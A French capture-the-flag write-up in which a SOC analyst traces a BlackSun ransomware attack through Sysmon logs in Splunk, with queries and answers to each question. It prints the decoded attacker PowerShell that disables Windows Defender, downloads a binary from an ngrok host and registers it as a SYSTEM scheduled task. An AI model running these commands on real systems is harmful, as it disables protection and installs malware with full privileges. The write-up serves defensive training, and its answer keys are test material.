# PS Eclipse — 1. Une tentative de ransomware dans Splunk

Analyste SOC chez le MSSP **TryNotHackMe**, on reçoit la demande d'un client : la machine de **Keegan** fonctionne, mais certains fichiers portent une **extension étrange**. Le client craint une **tentative de ransomware** sur ce poste, le **lundi 16 mai 2022**.

**Mission** : reconstituer ce qui s'est passé sur le poste à partir des logs **Sysmon** centralisés dans **Splunk**.

| Élément | Détail |
|:--|:--|
| **Index** | `main` |
| **Période** | Du 16 au 30 mai 2022 |
| **Poste** | `DESKTOP-TBV8NEF` |
| **Utilisateur** | `DESKTOP-TBV8NEF\keegan` |
| **Source** | `WinEventLog:Microsoft-Windows-Sysmon/Operational` |

| Event ID Sysmon | Utilisation dans la room |
|:-:|:--|
| **1** | Création de processus : commande PowerShell encodée, tâches planifiées |
| **11** | Création de fichier : script, note de rançon, fond d'écran |
| **22** | Requête DNS : serveur contacté par le binaire |

> [!TIP]
> Voir les fiches [Splunk](../../02-Notes/10-Cheatsheet_Splunk.md) et [Windows Sysmon](../../02-Notes/04-Cheatsheet_Windows_Sysmon.md).

---

## 1. Questions

### Question 1 — Un binaire suspect a été téléchargé sur le poste : quel est son nom ?

**Méthode** : lister les processus lancés par Keegan, puis ouvrir le champ **CommandLine** dans la barre de gauche.

```spl
index=main User="DESKTOP-TBV8NEF\\keegan" EventCode=1
```

![Processus de keegan](00-Images/search_keegan.png)

![Valeurs de CommandLine](00-Images/commandline_keegan.png)

Trois commandes sortent du lot, chacune exécutée **3 fois** :

| Commande | Rôle |
|:--|:--|
| `schtasks.exe /Create /TN OUTSTANDING_GUTTER.exe …` | Création d'une tâche planifiée |
| `schtasks.exe /Run /TN OUTSTANDING_GUTTER.exe` | Lancement de la tâche |
| `powershell.exe -exec bypass -enc UwBlAHQALQBN…` | **PowerShell encodé**, en contournant la politique d'exécution |

On décode la commande PowerShell dans CyberChef avec **From Base64** puis **Decode text (UTF-16LE)**, le format de l'option `-enc` (même méthode que dans Boogeyman 1) :

![Décodage de la commande PowerShell](00-Images/cyberchef_decode.png)

```powershell
Set-MpPreference -DisableRealtimeMonitoring $true;
wget http://886e-181-215-214-32.ngrok.io/OUTSTANDING_GUTTER.exe -OutFile C:\Windows\Temp\OUTSTANDING_GUTTER.exe;
SCHTASKS /Create /TN "OUTSTANDING_GUTTER.exe" /TR "C:\Windows\Temp\COUTSTANDING_GUTTER.exe" /SC ONEVENT /EC Application /MO *[System/EventID=777] /RU "SYSTEM" /f;
SCHTASKS /Run /TN "OUTSTANDING_GUTTER.exe"
```

| Étape | Ce que fait la commande |
|:-:|:--|
| 1 | **Désactive la protection en temps réel** de Windows Defender |
| 2 | **Télécharge** le binaire dans `C:\Windows\Temp\` |
| 3 | Crée une **tâche planifiée** qui l'exécute en **SYSTEM** |
| 4 | **Lance** immédiatement la tâche |

**Réponse** : `OUTSTANDING_GUTTER.exe`

### Question 2 — Depuis quelle adresse le binaire a-t-il été téléchargé ? (avec `http://`, défangée)

L'adresse apparaît dans la commande décodée : `http://886e-181-215-214-32.ngrok.io/OUTSTANDING_GUTTER.exe`.

![Défangage de l'URL](00-Images/defang_url.png)

**Ngrok** est un service légitime de **tunnel** : il expose un serveur local sur Internet via un sous-domaine aléatoire. Les attaquants l'utilisent pour héberger un payload ou un C2 sans exposer leur propre IP.

**Réponse** : `hxxp[://]886e-181-215-214-32[.]ngrok[.]io`

### Question 3 — Quel exécutable Windows a servi à télécharger le binaire ? (chemin complet)

**Méthode** : ouvrir l'événement de la commande encodée et lire le champ **Image**.

![Détail de l'événement PowerShell](00-Images/powershell_event.png)

**Réponse** : `C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe`

### Question 4 — Quelle commande configure le binaire pour qu'il s'exécute avec des privilèges élevés ?

```spl
index=main EventCode=1
```

Puis champ **CommandLine** → **Top values**.

![Commandes schtasks](00-Images/schtasks_values.png)

| Option | Signification |
|:--|:--|
| `/Create /TN OUTSTANDING_GUTTER.exe` | Crée une tâche nommée comme le binaire |
| `/TR C:\Windows\Temp\COUTSTANDING_GUTTER.exe` | Programme à lancer (avec une **faute de frappe** de l'attaquant : `COUTSTANDING`) |
| `/SC ONEVENT /EC Application /MO *[System/EventID=777]` | Déclenchée quand l'événement **777** apparaît dans le journal Application |
| `/RU SYSTEM` | Exécutée avec le compte **SYSTEM** : le plus haut niveau de privilège |
| `/f` | Force la création, même si la tâche existe déjà |

**Réponse** : `"C:\Windows\system32\schtasks.exe" /Create /TN OUTSTANDING_GUTTER.exe /TR C:\Windows\Temp\COUTSTANDING_GUTTER.exe /SC ONEVENT /EC Application /MO *[System/EventID=777] /RU SYSTEM /f`

### Question 5 — Avec quelles permissions le binaire s'exécute-t-il, et quelle commande le lance ? (format : `User;CommandLine`)

La question en contient en fait **deux**, et le format `User;CommandLine` demande d'assembler les deux réponses.

| Partie | Où trouver la réponse | Valeur |
|:--|:--|:--|
| **Avec quel compte le binaire tourne-t-il ?** | Dans la commande `/Create` de la question 4 : l'option **`/RU SYSTEM`** (*Run as User*) | `NT AUTHORITY\SYSTEM` (nom complet du compte SYSTEM) |
| **Quelle commande le lance ?** | La deuxième commande `schtasks` du tableau : la tâche ne se déclenche que sur l'événement 777, l'attaquant la lance donc **immédiatement** avec `/Run` | `"C:\Windows\system32\schtasks.exe" /Run /TN OUTSTANDING_GUTTER.exe` |

La commande `/Run` ne porte aucun privilège elle-même : elle dit seulement « exécute la tâche maintenant ». C'est la **tâche** qui porte le `/RU SYSTEM`.

J'ai d'abord trouvé la réponse par déduction. Pour la **prouver**, on cherche le processus du binaire lui-même et le compte sous lequel il tourne :

```spl
index=main EventCode=1 Image="*OUTSTANDING_GUTTER*"
| table _time, User, Image, ParentImage
```

![Le binaire exécuté en SYSTEM](00-Images/binaire_system.png)

| Champ | Valeur | Ce que ça prouve |
|:--|:--|:--|
| `_time` | 2022-05-16 13:34:23 | Exécution juste après le `/Run` |
| `User` | **`NT AUTHORITY\SYSTEM`** | Le binaire tourne bien avec les **privilèges maximaux** |
| `Image` | `C:\Windows\Temp\OUTSTANDING_GUTTER.exe` | C'est bien le binaire téléchargé |
| `ParentImage` | **`C:\Windows\System32\svchost.exe`** | Il est lancé par le **service Planificateur de tâches** (hébergé dans `svchost.exe`), et non directement par keegan |

> [!NOTE]
> Un exécutable lancé depuis `C:\Windows\Temp\` avec `svchost.exe` comme parent et le compte SYSTEM est la signature typique d'une **tâche planifiée malveillante**.

**Réponse** : `NT AUTHORITY\SYSTEM;"C:\Windows\system32\schtasks.exe" /Run /TN OUTSTANDING_GUTTER.exe`

### Question 6 — Le binaire s'est connecté à un serveur distant : lequel ? (avec `http://`, défangé)

**Méthode** : chercher les requêtes **DNS** (Event ID **22**) vers ngrok.

```spl
index=main ngrok EventCode=22
```

![Requêtes DNS vers ngrok](00-Images/dns_ngrok.png)

Le champ **QueryName** montre un **second sous-domaine ngrok**, différent de celui du téléchargement : `9030-181-215-214-32.ngrok.io`, résolu vers `3.22.30.40`.

**Réponse** : `hxxp[://]9030-181-215-214-32[.]ngrok[.]io`

### Question 7 — Un script PowerShell a été téléchargé au même endroit que le binaire : quel est son nom ?

```spl
index=main ps1
```

![Création du script](00-Images/script_ps1.png)

Event ID **11** : `powershell.exe` crée **`C:\Windows\Temp\script.ps1`**, dans le même dossier que `OUTSTANDING_GUTTER.exe`.

**Réponse** : `script.ps1`

### Question 8 — Le script a été signalé comme malveillant : quel est son vrai nom ?

**Méthode** : copier le hash depuis le champ **Hashes** de l'événement, puis le chercher dans VirusTotal.

![Hash du script](00-Images/script_ps1_hash.png)

```text
SHA256 = E5429F2E44990B3D4E249C566FBF19741E671C0E40B809F87248D9EC9114BEF9
```

![Le script dans VirusTotal](00-Images/vt_blacksun_ps1.png)

VirusTotal : **38/61**, et dans **Details → Names**, le nom d'origine **`BlackSun.ps1`**. **BlackSun** est un ransomware écrit en PowerShell.

**Réponse** : `BlackSun.ps1`

### Question 9 — Une note de rançon a été enregistrée sur le disque : quel est son chemin complet ?

```spl
index=main txt
```

![Création de la note de rançon](00-Images/ransom_note.png)

**Réponse** : `C:\Users\keegan\Downloads\vasg6b0wmw029hd\BlackSun_README.txt`

### Question 10 — Le script a enregistré une image pour remplacer le fond d'écran : quel est son chemin complet ?

```spl
index=main blacksun
```

![Fichiers liés à BlackSun](00-Images/wallpaper.png)

La recherche montre aussi un fichier **chiffré** : `enc-toolset.7z.BlackSun`. C'est l'**extension étrange** que le client avait remarquée.

**Réponse** : `C:\Users\Public\Pictures\blacksun.jpg`

---

> [!TIP]
> **À retenir**
> - Un `powershell.exe -exec bypass -enc …` se décode avec **From Base64** puis **Decode text (UTF-16LE)**.
> - Pour suivre une attaque dans Sysmon : **Event 1** (processus), **Event 11** (fichiers créés), **Event 22** (DNS).
> - Le **hash** dans le champ `Hashes` permet de retrouver le vrai nom d'un script renommé via VirusTotal.
